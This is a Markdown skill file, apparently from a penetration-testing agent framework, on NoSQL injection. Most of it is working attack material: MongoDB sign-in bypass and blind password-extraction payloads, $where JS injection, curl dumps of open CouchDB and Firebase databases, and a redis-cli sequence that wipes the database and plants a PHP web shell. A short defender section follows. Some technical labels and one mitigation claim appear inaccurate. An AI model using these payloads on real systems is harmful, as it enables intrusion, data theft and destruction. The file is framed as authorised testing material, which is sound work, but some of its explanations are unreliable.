---
name: NoSQL injection
description: Tests MongoDB operators and CouchDB, Firebase and Redis inputs for sign-in bypass or data access. Use when a target stores data in NoSQL.
category: Web
keywords: ["$ne", "$gt", "$where", "$regex"]
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# NoSQL injection

NoSQL stores parse JSON / native objects. When user input becomes part
of a query object (not just a value), control flows into the query.

## 1. MongoDB — most common target

### Auth bypass
```json
// Vulnerable: db.users.findOne({user: req.body.user, pass: req.body.pass})
POST /login
{"user": {"$ne": null}, "pass": {"$ne": null}}      // returns first user
{"user": "admin", "pass": {"$gt": ""}}              // admin if pw exists
{"user": "admin", "pass": {"$regex": "^A"}}         // blind char extraction
```

### Server-side JS injection
```json
{"$where": "this.user == 'admin' && sleep(5000)"}   // time-based
{"$where": "function() { return this.user.length > 0 && this.user.match(/^a/) }"}
```
`$where` was deprecated in Mongo 4.4 — still appears in legacy.

### Operator extraction (blind)
```bash
# Burp Intruder w/ payload list
for char in {a..z}; do
  curl -s -X POST $TARGET/login \
    -d "{\"user\":\"admin\",\"pass\":{\"\$regex\":\"^${char}\"}}" \
    | grep -q "success" && echo "char: $char"
done
```

## 2. CouchDB
```bash
# Admin party (no auth required)
curl http://target:5984/_all_dbs
curl http://target:5984/_users/_all_docs
# Then read/modify any document
```

## 3. Firebase Realtime Database
```bash
# Public-read databases (most common misconfig)
curl https://YOUR-FIREBASE-PROJECT.firebaseio.com/.json
# Returns entire DB if rules are "true"
```

## 4. Redis
```bash
# Unauth Redis (still common on internal nets, occasionally exposed)
redis-cli -h target -p 6379 INFO
# Module loading attack if running as root + module dir writable
redis-cli -h target FLUSHALL
redis-cli -h target SET dir /var/www/html
redis-cli -h target SET dbfilename shell.php
redis-cli -h target SET payload "<?php system($_GET['c']); ?>"
redis-cli -h target SAVE
```

## 5. Tools

- **NoSQLMap** — automated mongo injection (`nosqlmap.py`)
- **mongoaudit** — config scanner
- Burp Intruder w/ payloads/NoSQL Injection/ as wordlist
- **fuzzdb** — has NoSQL payload variants

## 6. PoC

```bash
# Mongo auth bypass via curl
curl -s -X POST $TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$ne": null}, "password": {"$ne": null}}' \
  | jq

# If logged-in-as-admin → critical
```

## 7. Severity

| Bug | Severity |
|---|---|
| Auth bypass via `$ne` | Critical 9.8 |
| Blind char extraction of all user data | Critical 9.0 |
| `$where` JS injection → RCE-adjacent (mongo runs the JS) | Critical 9.8 |
| Public CouchDB / Firebase | Critical (depends on data sensitivity) |
| Unauth Redis on internal net | High 7-8 |

## 8. Defender

```javascript
// Sanitize/typecheck before query
if (typeof req.body.user !== 'string') return res.status(400).send();
if (typeof req.body.pass !== 'string') return res.status(400).send();

// Or use parameterized queries / Mongo ODM (Mongoose schemas)
User.findOne({user: req.body.user}).select('+password');

// Disable $where globally
mongoose.set('strictQuery', true);
```

## Cross-references
- Upstream catalog: PayloadsAllTheThings (github.com/swisskyrepo/PayloadsAllTheThings) NoSQL Injection/
- SQLi (different attack class, similar mindset): `skills/exploit/web/sqli.md`
